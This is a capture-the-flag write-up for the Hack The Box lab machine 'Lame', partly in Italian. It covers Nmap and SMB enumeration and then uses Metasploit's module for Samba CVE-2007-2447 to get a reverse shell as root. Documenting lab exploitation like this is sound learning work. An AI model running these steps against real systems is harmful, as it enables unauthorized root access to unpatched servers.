# HTB - Lame

## 1. Target
- Machine: Lame 
- IP: 10.129.67.130 
- OS: Linux 
- Difficulty: Easy
## 2. Recon 
### Nmap
```bash
nmap -sC -sV 10.129.67.130 --top-ports 1000
```

### Results

- 21/tcp → FTP → vsftpd 2.3.4
- 22/tcp → SSH → OpenSSH 4.7p1
- 139/tcp → SMB → Samba
- 445/tcp → SMB → Samba

## 3. Enumeration
Anonymous login was allowed.
```bash
ftp 10.129.67.130
```
The FTP directory was empty and anonymous upload was not possible.
### SMB
SMB shares were enumerated with:
```bash
smbclient -L //10.129.67.130
``` 
smbclient -L //10.129.67.130

### Results 
The following SMB shares were discovered: 
- `tmp` 
- `opt` 
- `print$` 
- `IPC$` 
- `ADMIN$
We connected to the `tmp` share:

```bash
smbclient //10.129.67.130/tmp
```
The share was accessible without a password

We listed the contents of the share: 
```text
ls
```
The share contained the following files and directories:

- `vgauthsvclog.txt.0`
- `.ICE-unix`
- `vmware-root`
- `.X11-unix`
- `.X0-lock`
- `5605.jsvc_up`

We downloaded `vgauthsvclog.txt.0` for further analysis:
```text
get vgauthsvclog.txt.0
```
The file contained VMware authentication service information, but no useful credentials or direct path to shell access were found.

## 4. Initial Access
### Samba Version

The Nmap scan identified Samba 3.0.20 running on the target.

Because this is an old Samba version, I investigated whether known vulnerabilities affected this version.

I identified CVE-2007-2447, a command execution vulnerability affecting certain Samba 3.0.x versions.

The vulnerability allows command execution through the `username map script` functionality.

### Exploitation 
I used Metasploit to exploit CVE-2007-2447. 
```text
 search CVE-2007-2447
 use 0 
 show options
```
The exploit required the target IP (`RHOSTS`) and the attacker's HTB VPN IP (`LHOST`).

```text
set RHOSTS 10.129.67.130
set LHOST 10.10.15.217 (tun0)
run
```
The exploit successfully opened a reverse shell on the target.
### Shell Verification

After obtaining the shell, I verified the current user and system:
```bash
whoami
id
hostname
```
The commands returned:
root
root
lame

This confirmed that the exploit provided a root shell directly.

### Questo ci porta a una conclusione importante 
Abbiamo ottenuto: 
**Samba 3.0.20** 
↓ **CVE-2007-2447** 
↓ **Command Execution** 
↓ **Reverse Shell** 
↓ **root** 
Quindi **non abbiamo fatto privilege escalation**. L'exploit ci ha dato direttamente un shell con privilegi `root`.

## 5. Privilege Escalation
Privilege escalation was not required. The Samba exploit provided a root shell directly.

## 6. Flags 
After obtaining a root shell, I was able to access the flags on the system. The root shell confirmed full administrative access to the machine.

## 7. Attack Path
1. Nmap identified FTP, SSH and SMB. 
2. Anonymous FTP access was available, but the directory was empty and uploads were not possible. 
3. SMB enumeration revealed accessible shares, including `tmp`. 
4. The `tmp` share was accessible without a password, but no useful credentials were found. 
5. Nmap identified Samba 3.0.20. 
6. I investigated known vulnerabilities affecting this version. 
7. CVE-2007-2447 allowed command execution through Samba's `username map script` functionality. 
8. Metasploit was used to exploit the vulnerability. 
9. A reverse shell was obtained. 
10. The shell was running as `root`.

## 8. Tools Used
- Nmap - FTP - smbclient - Metasploit Framework - netstat - iptables

## 9. Important Commands
```bash
nmap -sC -sV 10.129.67.130 --top-ports 1000

FTP
ftp 10.129.67.130

SMB
smbclient -L //10.129.67.130 smbclient //10.129.67.130/tmp

Local Enumeration 
netstat -tnlp 
iptables -L -n -v

Shell verification
whoami 
id 
hostname
```



## 10. What I Learned
 1. `0.0.0.0` means that a service is listening on all local IPv4 interfaces, although a firewall can still block external connections. 
 2. `RHOSTS` is the target, while `LHOST` is my machine's IP address used to receive the reverse shell. 
 3. CVE-2007-2447 allowed command execution through Samba's `username map script` functionality. In this case, the command execution was used to obtain a reverse shell. 
 4. Privilege escalation was not required because the shell was already running as `root`.
